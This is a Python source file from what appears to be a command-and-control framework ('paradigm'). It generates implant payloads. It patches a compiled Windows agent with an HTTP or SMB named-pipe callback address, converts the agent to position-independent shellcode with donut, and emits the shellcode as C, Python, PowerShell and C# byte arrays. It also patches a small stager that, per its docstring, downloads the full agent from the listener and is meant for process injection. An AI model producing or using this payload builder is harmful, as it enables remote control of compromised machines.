#!/usr/bin/env python3
"""Shellcode stager — native C agent compiled to position-independent shellcode via donut."""

import base64
import struct
import tempfile
import os
from pathlib import Path

import donut

_STAGERS_DIR = Path(__file__).resolve().parent
_BUILD_DIR = Path(__file__).resolve().parents[4] / "build"
_INSTALL_DIR = Path.home() / ".local" / "share" / "paradigm"

CONFIG_MARKER = b"PARADIGM_CFG_V1\x00"
TRANSPORT_HTTP = 0
TRANSPORT_SMB = 1


def _find_agent_exe(arch: str = "x64") -> Path:
    """Locate the pre-compiled agent binary."""
    name = f"agent_{arch}.exe"
    # Check build/ dir first (dev), then installed location
    for d in [_BUILD_DIR, _INSTALL_DIR]:
        p = d / name
        if p.is_file():
            return p
    raise FileNotFoundError(
        f"Agent binary '{name}' not found. Run 'make agent' to compile."
    )


def _patch_config(exe_bytes: bytes, transport: int, url: str, sleep_ms: int) -> bytes:
    """Find the config marker in the binary and patch the config struct.

    Struct layout (packed):
        char     marker[16]   — "PARADIGM_CFG_V1\\0"
        uint32_t transport    — 0=HTTP, 1=SMB
        uint32_t sleep_ms
        char     url[512]     — null-terminated
    """
    idx = exe_bytes.find(CONFIG_MARKER)
    if idx == -1:
        raise ValueError("Config marker not found in agent binary")

    # Build patched config
    marker = CONFIG_MARKER  # 16 bytes
    transport_bytes = struct.pack("<I", transport)  # 4 bytes
    sleep_bytes = struct.pack("<I", sleep_ms)  # 4 bytes
    url_bytes = url.encode("utf-8")[:511].ljust(512, b"\x00")  # 512 bytes

    patched_config = marker + transport_bytes + sleep_bytes + url_bytes
    # Total: 16 + 4 + 4 + 512 = 536 bytes

    out = bytearray(exe_bytes)
    out[idx:idx + len(patched_config)] = patched_config
    return bytes(out)


def _to_shellcode(patched_exe: bytes, arch: str = "x64") -> bytes:
    """Convert a patched PE to shellcode using donut."""
    # donut.create() needs a file path
    with tempfile.NamedTemporaryFile(suffix=".exe", delete=False) as tmp:
        tmp.write(patched_exe)
        tmp_path = tmp.name

    try:
        arch_num = 2 if arch == "x64" else 1  # donut: 1=x86, 2=amd64

        shellcode = donut.create(
            file=tmp_path,
            arch=arch_num,
        )
        if not shellcode:
            raise RuntimeError("donut.create() returned empty output")
        return shellcode
    finally:
        os.unlink(tmp_path)


def _format_shellcode(raw: bytes) -> dict:
    """Format raw shellcode bytes into various output representations."""
    b64 = base64.b64encode(raw).decode()
    hex_str = raw.hex()

    # C array
    c_items = ", ".join(f"0x{b:02x}" for b in raw)
    c_array = f"unsigned char buf[] = {{ {c_items} }};\n// Size: {len(raw)}"

    # Python
    py_hex = "".join(f"\\x{b:02x}" for b in raw)
    python_str = f'buf = b"{py_hex}"\n# Size: {len(raw)}'

    # PowerShell
    ps_items = ",".join(f"0x{b:02x}" for b in raw)
    powershell_str = f"[Byte[]] $buf = {ps_items}\n# Size: {len(raw)}"

    # C#
    cs_items = ", ".join(f"0x{b:02x}" for b in raw)
    csharp_str = (
        f"byte[] buf = new byte[{len(raw)}] {{ {cs_items} }};"
    )

    return {
        "base64": b64,
        "hex": hex_str,
        "c_array": c_array,
        "python": python_str,
        "powershell": powershell_str,
        "csharp": csharp_str,
    }


def compute_shellcode_variants(listener_info: dict) -> dict:
    """Compute shellcode output variants for a listener. Called by the stager route."""
    listener_type = listener_info.get("type", "http")
    arch = "x64"  # default; could be parameterized later

    if listener_type == "smb":
        transport = TRANSPORT_SMB
        host = listener_info.get("callback_host", "127.0.0.1")
        pipe_name = listener_info.get("pipe_name", "paradigm")
        url = f"\\\\{host}\\pipe\\{pipe_name}"
    else:
        transport = TRANSPORT_HTTP
        proto = "https" if listener_info.get("tls") else "http"
        host = listener_info.get("callback_host", "127.0.0.1")
        port = listener_info.get("callback_port", 80)
        url = f"{proto}://{host}:{port}"

    sleep_ms = 2000

    # Find and patch binary
    exe_path = _find_agent_exe(arch)
    exe_bytes = exe_path.read_bytes()
    patched = _patch_config(exe_bytes, transport, url, sleep_ms)

    # Convert to shellcode
    raw = _to_shellcode(patched, arch)

    # Format into variants
    formats = _format_shellcode(raw)

    result = {
        "listener": listener_info,
        "shellcode_base64": formats["base64"],
        "shellcode_hex": formats["hex"],
        "shellcode_c_array": formats["c_array"],
        "shellcode_python": formats["python"],
        "shellcode_powershell": formats["powershell"],
        "shellcode_csharp": formats["csharp"],
        "shellcode_size": len(raw),
        "shellcode_arch": arch,
    }

    # Also include the small ASM stager if available
    try:
        stager_raw = get_stager(listener_info, arch)
        stager_formats = _format_shellcode(stager_raw)
        result["stager_base64"] = stager_formats["base64"]
        result["stager_hex"] = stager_formats["hex"]
        result["stager_c_array"] = stager_formats["c_array"]
        result["stager_python"] = stager_formats["python"]
        result["stager_powershell"] = stager_formats["powershell"]
        result["stager_csharp"] = stager_formats["csharp"]
        result["stager_size"] = len(stager_raw)
    except FileNotFoundError:
        pass

    return result


def get_stager(listener_info: dict, arch="x64") -> bytes:
    """Return the small (~2.5KB) ASM stager shellcode, patched with config.

    The stager downloads the full C agent (stage 2) from the listener at
    runtime, so it stays tiny and suitable for process injection.
    """
    stager_bin = _BUILD_DIR / "stager.bin"
    if not stager_bin.is_file():
        stager_bin = _INSTALL_DIR / "stager.bin"
    if not stager_bin.is_file():
        raise FileNotFoundError(
            "stager.bin not found. Run 'nasm -f bin -o build/stager.bin "
            "src/paradigm/server/stagers/stager.asm' to assemble."
        )
    raw = stager_bin.read_bytes()

    listener_type = listener_info.get("type", "http")
    if listener_type == "smb":
        transport = TRANSPORT_SMB
        host = listener_info.get("callback_host", "127.0.0.1")
        pipe_name = listener_info.get("pipe_name", "paradigm")
        url = f"\\\\{host}\\pipe\\{pipe_name}"
    else:
        transport = TRANSPORT_HTTP
        proto = "https" if listener_info.get("tls") else "http"
        host = listener_info.get("callback_host", "127.0.0.1")
        port = listener_info.get("callback_port", 80)
        url = f"{proto}://{host}:{port}"

    return bytes(_patch_config(raw, transport, url, 5000))


def get_shellcode(agent_ip, agent_port, use_tls, tls_thumbprint=None, arch="x64"):
    """Return raw shellcode bytes for HTTP transport."""
    proto = "https" if use_tls else "http"
    url = f"{proto}://{agent_ip}:{agent_port}"

    exe_path = _find_agent_exe(arch)
    exe_bytes = exe_path.read_bytes()
    patched = _patch_config(exe_bytes, TRANSPORT_HTTP, url, 2000)
    return _to_shellcode(patched, arch)


def get_shellcode_smb(callback_host, pipe_name, arch="x64"):
    """Return raw shellcode bytes for SMB transport."""
    url = f"\\\\{callback_host}\\pipe\\{pipe_name}"

    exe_path = _find_agent_exe(arch)
    exe_bytes = exe_path.read_bytes()
    patched = _patch_config(exe_bytes, TRANSPORT_SMB, url, 2000)
    return _to_shellcode(patched, arch)
